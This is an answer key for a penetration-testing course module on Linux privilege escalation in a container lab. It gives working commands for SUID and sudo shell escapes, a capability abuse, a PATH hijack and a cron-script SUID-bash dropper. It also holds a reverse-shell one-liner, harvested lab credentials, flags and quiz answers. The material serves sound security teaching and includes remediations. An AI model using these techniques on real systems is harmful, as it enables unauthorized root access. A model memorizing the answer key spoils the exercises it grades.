# Answers: Linux Privilege Escalation — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 14 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. All commands run inside
`pen200-m14-target`. Start the foothold with `docker exec -it -u student pen200-m14-target bash`; the
SSH pivot is on `127.0.0.1:2222`. Flags and credentials are fixed lab constants (revealed below) —
attempt each exercise first.

**Solution summary (for self-checking):**

| Ex. | Vector | Key answer |
|-----|--------|-----------|
| 1 | Enumeration | 6 findings: SUID `find`, `cap_setuid` on `/opt/tools/pyadmin`, SUID `netcheck`, sudo `less`, world-writable cron `healthcheck.sh`, leaked devops creds/key (+ kernel/NFS notes) |
| 2 | SUID / capability | `find . -exec /bin/sh -p \;` ; `pyadmin -c 'os.setuid(0)...'` ; `PATH=/tmp:$PATH netcheck` |
| 3 | sudo | `sudo /usr/bin/less /var/log/sysmonitor.log` → `!/bin/sh` |
| 4 | cron | append SUID-bash drop to world-writable `/opt/maintenance/healthcheck.sh` → `/tmp/rootbash -p` |
| 5 | pivot | key `/srv/backups/id_devops.bak` + password in `config.php.bak` → `devops` → `sudo vim` → root |
| 6 | ID only | kernel 4.4.0-116 → DirtyCOW CVE-2016-5195 (and friends); `/etc/exports` `no_root_squash` |
| Flags | | `/root/flag.txt` = `PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}` ; `/home/devops/user.txt` = `PEN200-M14-USER{devops_ssh_key_reuse}` |

---

## Exercise 1 — Enumerate the escalation surface

```bash
id                                            # uid=1000(student) gid=1000(student) groups=1000(student)
sudo -l                                       # may run /usr/bin/less /var/log/sysmonitor.log as root, NOPASSWD
uname -a                                      # host kernel (misleading in a container - see Ex 6)
cat /etc/os-release                           # Ubuntu 22.04 (image), but see /opt/notes for the inventory string

find / -perm -4000 -type f 2>/dev/null        # SUID
#   /usr/bin/find                 <- GTFOBins
#   /usr/local/bin/netcheck       <- custom, calls ps via PATH
#   (plus normal su/sudo/passwd/mount etc.)
find / -perm -2000 -type f 2>/dev/null        # SGID (nothing abusable here)

getcap -r / 2>/dev/null
#   /opt/tools/pyadmin cap_setuid=ep          <- capability abuse

cat /etc/crontab /etc/cron.d/* 2>/dev/null
#   * * * * * root /opt/maintenance/healthcheck.sh
ls -la /opt/maintenance/healthcheck.sh
#   -rwxrwxrwx 1 root root ...  <- world-writable, run by root

ls -la /var/backups /srv/backups /var/www/html 2>/dev/null
cat /var/www/html/config.php.bak | grep -i pass      # devops password in cleartext
ls -la /srv/backups/                                  # id_devops.bak (readable private key)
cat /opt/notes/system-build.txt                       # kernel/sudo version for CVE identification
cat /etc/exports                                      # no_root_squash
```

A thorough pass yields **six** candidate vectors (the five exploitable-in-lab plus the identify-only
kernel/NFS pair). linPEAS (optional) highlights the same set in red/yellow — SUID `find`/`netcheck`,
the `cap_setuid` binary, the sudo rule, the writable cron file, and the readable key. → **Any five of
the six, each with its discovering command, satisfies Exercise 1.**

---

## Exercise 2 — SUID/SGID and capability abuse

**(a) SUID `find`** (GTFOBins → *SUID*):

```bash
ls -la /usr/bin/find            # -rwsr-xr-x  (SUID set)
cd /tmp
find . -exec /bin/sh -p \; -quit
# sh-5.1# id   ->  uid=1000(student) euid=0(root)
sh-5.1# cat /root/flag.txt
#   PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}
```

`-p` is mandatory: without it the shell resets euid back to the real uid. `-quit` just stops `find`
after the first match so you get one clean shell.

**(b) Capability `cap_setuid`** on the python copy (GTFOBins → *Capabilities*):

```bash
getcap -r / 2>/dev/null | grep setuid
#   /opt/tools/pyadmin cap_setuid=ep
/opt/tools/pyadmin -c 'import os; os.setuid(0); os.system("/bin/bash")'
# root@debian-fileserver:/tmp# id   ->  uid=0(root)
```

Here `uid` is a full `0`, not just euid, because the process called `setuid(0)` itself — that is what
the capability permits.

**(c) Custom SUID + writable-PATH hijack** (`netcheck`):

```bash
cd /tmp
printf '#!/bin/bash\n/bin/bash -p\n' > ps
chmod +x ps
PATH=/tmp:$PATH /usr/local/bin/netcheck
# [netcheck] gathering process summary ...
# root@debian-fileserver:/tmp# id   ->  uid=0(root)
```

`netcheck` runs `setuid(0)` and then `system("ps aux")`. `system()` uses `/bin/sh -c`, which searches
`PATH`; because `/tmp` comes first, *our* `ps` runs — and because the real uid is already 0, the
shell keeps root. (Had `netcheck` not called `setuid(0)` first, dash would have dropped privileges
and the hijack would only give a student shell.)

→ **Exercise 2: root via SUID `find`, via `cap_setuid` `pyadmin`, and via the `netcheck` PATH
hijack; flag read.**

---

## Exercise 3 — sudo misconfiguration (GTFOBins)

```bash
sudo -l
#   User student may run the following commands:
#       (ALL) NOPASSWD: /usr/bin/less /var/log/sysmonitor.log
```

`less` is a pager, but GTFOBins lists it under *Sudo* because it can spawn a shell. Run the permitted
command exactly, then escape from the pager:

```bash
sudo /usr/bin/less /var/log/sysmonitor.log
#   (the file is empty; at the ':' prompt type the following and press Enter)
!/bin/sh
# sh-5.1# id   ->  uid=0(root)
sh-5.1# cat /root/flag.txt
#   PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}
```

The `!command` syntax in `less` runs a shell command; with no command it drops to a shell — as root,
because sudo ran `less` as root. → **Exercise 3: root via `sudo less` → `!/bin/sh`.**

(If the file were missing, `less` would exit; the lab ships an empty `/var/log/sysmonitor.log` so the
pager opens. Equivalent escapes exist for `vim`, `find`, `awk`, `nmap`, `tar`, etc.)

---

## Exercise 4 — Cron and writable files

Root's cron runs a world-writable script every minute:

```bash
cat /etc/cron.d/healthcheck
#   * * * * * root /opt/maintenance/healthcheck.sh
ls -la /opt/maintenance/healthcheck.sh
#   -rwxrwxrwx 1 root root ...    <- anyone can edit it
```

Append a payload that drops a SUID-root shell, then wait for the next minute:

```bash
printf '\ncp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash\n' >> /opt/maintenance/healthcheck.sh

# wait up to 60s, then:
ls -la /tmp/rootbash
#   -rwsr-xr-x 1 root root ... /tmp/rootbash     <- created by root's cron
/tmp/rootbash -p
# rootbash-5.1# id   ->  euid=0(root)
rootbash-5.1# cat /root/flag.txt
#   PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}
```

The SUID-bash drop is the cleanest cron payload: no listener, no network, and it persists after the
cron run so you can re-enter root at will. (A reverse shell `bash -i >& /dev/tcp/127.0.0.1/4444 0>&1`
to a local listener works too, but needs a catcher and dies when closed.) → **Exercise 4: root via
the writable cron script → SUID `/tmp/rootbash -p`.**

---

## Exercise 5 — Credential / SSH-key harvesting and the pivot chain

Harvest the two leaked `devops` secrets found in Exercise 1:

```bash
cat /var/www/html/config.php.bak | grep -i pass
#   $DB_PASS = 'D3v0ps_Summer2024!';   // reused for the system account
ls -la /srv/backups/
#   -rw-r--r-- 1 root root ... id_devops.bak      <- a readable OpenSSH private key
```

Become `devops` by **either** route:

```bash
# route A: the leaked password
su - devops           # password: D3v0ps_Summer2024!

# route B: the leaked SSH key (loopback SSH, host port 2222)
#   from your HOST: copy the key out first
docker cp pen200-m14-target:/srv/backups/id_devops.bak ./id_devops
chmod 600 ./id_devops
ssh -i ./id_devops devops@127.0.0.1 -p 2222
```

Read the user flag, then escalate `devops` → root via that account's sudo rule:

```bash
devops$ cat ~/user.txt
#   PEN200-M14-USER{devops_ssh_key_reuse}
devops$ sudo -l
#   (ALL) NOPASSWD: /usr/bin/vim
devops$ sudo /usr/bin/vim -c ':!/bin/sh'
# sh-5.1# id   ->  uid=0(root)
sh-5.1# cat /root/flag.txt
#   PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}
```

`vim`'s GTFOBins *Sudo* entry: `-c ':!/bin/sh'` runs a shell from inside vim, which sudo launched as
root. → **Exercise 5:** leaks in `config.php.bak` (password) and `/srv/backups/id_devops.bak` (key);
`user.txt` = `PEN200-M14-USER{devops_ssh_key_reuse}`; chain `student → devops → sudo vim → root`.

The password being *reused* between the app DB and the `devops` system account is the real lesson —
always test harvested secrets for reuse.

---

## Exercise 6 — Identify the kernel and NFS vectors (no exploitation)

**Kernel.** Read the inventory artefact and version strings:

```bash
cat /opt/notes/system-build.txt
#   Distribution : Ubuntu 16.04.4 LTS
#   Kernel       : 4.4.0-116-generic #140-Ubuntu x86_64
#   sudo         : 1.8.16
uname -a            # NOTE: reports the HOST kernel - a container shares it
```

A *4.4.0-116 / Ubuntu 16.04* host suggests well-known local-root candidates — most famously
**DirtyCOW (CVE-2016-5195)**, plus 4.4-era `AF_PACKET`/`waitid` bugs; the `sudo 1.8.16` line is also
within range of later sudo CVEs. For the report you would confirm the exact affected range (the
Module 09 matching discipline) and **read any PoC before running it**. You do **not** run a kernel
exploit here: a container shares the host kernel, so it would target your own machine and could panic
it — that is why this is an identify-only exercise. → Record: *kernel 4.4.0-116 → candidate
CVE-2016-5195 (DirtyCOW); not run (shared host kernel).*

**NFS `no_root_squash`.**

```bash
cat /etc/exports
#   /srv/share  192.168.56.0/24(rw,sync,no_root_squash,no_subtree_check)
```

Normally NFS squashes a remote client's root down to `nobody`; `no_root_squash` disables that, so a
client where you are root keeps **UID 0** on the share. The abuse (on a real two-host setup you own —
not in this container, which runs no NFS server): from a box where you are root, `mount` the export,
copy `/bin/bash` into it and `chmod 4755` it (written as UID 0 thanks to `no_root_squash`), then run
that SUID bash back on the server that hosts the share. → Record: the exact `no_root_squash` line and
the mount→drop-SUID→execute reasoning.

→ **Exercise 6: both vectors identified and explained; neither executed.**

---

## Exercise 7 — Capstone: unaided escalation and a vector report

After `./teardown.sh && ./setup.sh`, one clean, minimal path from `student` to the flag (the sudo
route is the fastest):

```bash
docker exec -it -u student pen200-m14-target bash
sudo -l                                                   # (ALL) NOPASSWD: /usr/bin/less ...
sudo /usr/bin/less /var/log/sysmonitor.log                # then: !/bin/sh
cat /root/flag.txt                                        # PEN200-M14-ROOT{r00t_squash_suid_sud0_cr0n}
```

The deliverable is the **vector report**. A complete one:

| # | Vector | Evidence | One-line remediation | ATT&CK |
|---|--------|----------|----------------------|--------|
| 1 | SUID `find` | `find / -perm -4000` shows `-rwsr-xr-x /usr/bin/find` | Remove the SUID bit (`chmod u-s`); it is not needed | T1548.001 |
| 2a | `cap_setuid` on `pyadmin` | `getcap -r /` → `cap_setuid=ep` | Remove the capability; never grant `cap_setuid` to an interpreter | T1548.001 |
| 2b | SUID `netcheck` + writable PATH | SUID binary calls `ps` by relative name | Use absolute paths in the binary; drop the SUID bit | T1548.001 |
| 3 | sudo `less` | `sudo -l` shows `NOPASSWD: /usr/bin/less ...` | Remove the rule; never grant sudo to a pager/editor | T1548.003 |
| 4 | world-writable cron script | `/opt/maintenance/healthcheck.sh` is `0777`, run by root | `chown root:root`, `chmod 755`; audit cron targets | T1053.003 |
| 5 | leaked devops password + SSH key, reused | `config.php.bak`, `/srv/backups/id_devops.bak` | Stop shipping backups to web/world-readable paths; rotate the key; unique passwords | T1552.004 |
| 6a | old kernel | build note: 4.4.0-116 | Patch the kernel; track versions against a CVE feed | T1068 |
| 6b | NFS `no_root_squash` | `/etc/exports` | Re-enable `root_squash`; export minimally with `nosuid` | T1548 |

→ **Exercise 7:** a reproduced single escalation plus the six-row report with evidence, fixes and
≥3 ATT&CK IDs.

---

## Self-check quiz

1. Of everything you can run as the foothold user, which **single command** most often reveals the
   fastest root, and why?
2. You run `find . -exec /bin/sh \;` from a SUID-root `find` and land in a shell where `id` shows
   `uid=1000 euid=1000`. What went wrong, and what is the fix?
3. `/opt/tools/pyadmin` has no SUID bit yet `getcap` shows `cap_setuid=ep`. Explain how a non-root
   user becomes root with it, and why the missing SUID bit does not matter.
4. The custom SUID `netcheck` calls `system("ps aux")`. Why does setting `PATH=/tmp:$PATH` with a fake
   `ps` give root, and what single line in the C source is the reason it escalates at all?
5. `sudo -l` shows `(ALL) NOPASSWD: /usr/bin/less /var/log/sysmonitor.log`. Why is granting sudo on a
   *pager* equivalent to granting a root shell? Give the exact escape.
6. In the cron exercise, why is dropping a **SUID copy of bash** a better payload than a reverse
   shell? Give one advantage of each.
7. You find `/opt/maintenance/healthcheck.sh` is `-rwxrwxrwx` and runs from root's crontab. Describe
   the escalation in two sentences, including the timing consideration.
8. You harvest a password from a web `config.php.bak`. Name two distinct ways that single finding can
   lead to root on this host, and state the general lesson about harvested credentials.
9. Why does this lab make the kernel and NFS vectors **identify-only** rather than something you
   exploit? Give the concrete technical reason for each.
10. For each of SUID abuse, sudo misconfig, and the writable cron script, give the one-line
    remediation and the MITRE ATT&CK technique ID.

### Answers

1. **`sudo -l`.** It states exactly which commands your account may run as root and whether a password
   is required; most Linux local-root in practice is a permissive or shell-capable sudo rule, so this
   one command frequently ends the hunt before any exploitation. (The SUID `find` is the close
   runner-up.)
2. The shell **dropped privileges** because the real uid (1000) differs from the effective uid and
   `sh`/`bash` reset euid to ruid at startup unless told not to. Add **`-p`**:
   `find . -exec /bin/sh -p \;` keeps `euid=0`.
3. `cap_setuid+ep` grants the binary the specific root power to change its UID, so the program itself
   calls `os.setuid(0)` and then spawns a shell as a normal root process
   (`pyadmin -c 'import os; os.setuid(0); os.system("/bin/bash")'`). Capabilities are an independent
   mechanism from the SUID bit — the bit is one way to gain privilege, a capability is another, and
   `cap_setuid` alone is sufficient.
4. `system()` runs `/bin/sh -c "ps aux"`, and `sh` resolves the bare name `ps` through `PATH`; with
   `/tmp` first, your fake `ps` runs instead. It escalates only because the C source calls
   **`setuid(0)` before `system()`** — that sets the real uid to 0, so the child shell does not drop
   privileges. Without that line the hijacked command would run as the student.
5. Because `less` can shell out: at its prompt `!command` runs an arbitrary command, and since sudo
   launched `less` as root, that command runs as root. Exact escape:
   `sudo /usr/bin/less /var/log/sysmonitor.log` then type `!/bin/sh`. Any sudo-permitted program that
   can run commands, read, or write arbitrary files is effectively a root shell.
6. The SUID-bash drop needs **no network and no listener**, and it **persists** after the cron run so
   you can re-enter root any time (`/tmp/rootbash -p`); a reverse shell needs a catcher and dies when
   the connection closes. Advantage of the reverse shell: it can escape an environment where you
   cannot keep a file (e.g. `noexec`/ephemeral `/tmp`) and gives an interactive session straight to
   your listener.
7. Because the script is world-writable and root runs it every minute, append a payload (e.g.
   `cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash`), then **wait up to 60 seconds** for the
   next cron tick before using `/tmp/rootbash -p`. The timing consideration is that nothing happens
   until cron next fires, so you must wait out the full interval before concluding it failed.
8. (i) The password is **reused** for the `devops` *system* account, so `su - devops` works and
   `devops` then has `sudo vim` → root; (ii) the same `devops` is reachable via the leaked SSH key on
   `127.0.0.1:2222`, reaching the same `sudo vim` → root. General lesson: **always test harvested
   secrets for reuse** across accounts and services — passwords and keys are reused constantly.
9. **Kernel:** a container shares the **host's** kernel, so `uname` reports the host and a kernel
   exploit would attack and could crash your own machine — you only *identify* the candidate CVE.
   **NFS:** `no_root_squash` is just a line in `/etc/exports`; there is no NFS server running in the
   container, and the real abuse needs a second host you own where you are root to mount the share —
   so you *explain* the mount→drop-SUID→execute path rather than run it.
10. **SUID abuse** → remove the SUID bit (`chmod u-s <binary>`), **T1548.001**. **sudo misconfig** →
    remove/tighten the rule, never grant sudo to shell-capable programs, **T1548.003**. **Writable
    cron script** → `chown root:root` and `chmod 755` the script (not world-writable) and audit every
    path cron runs, **T1053.003**.
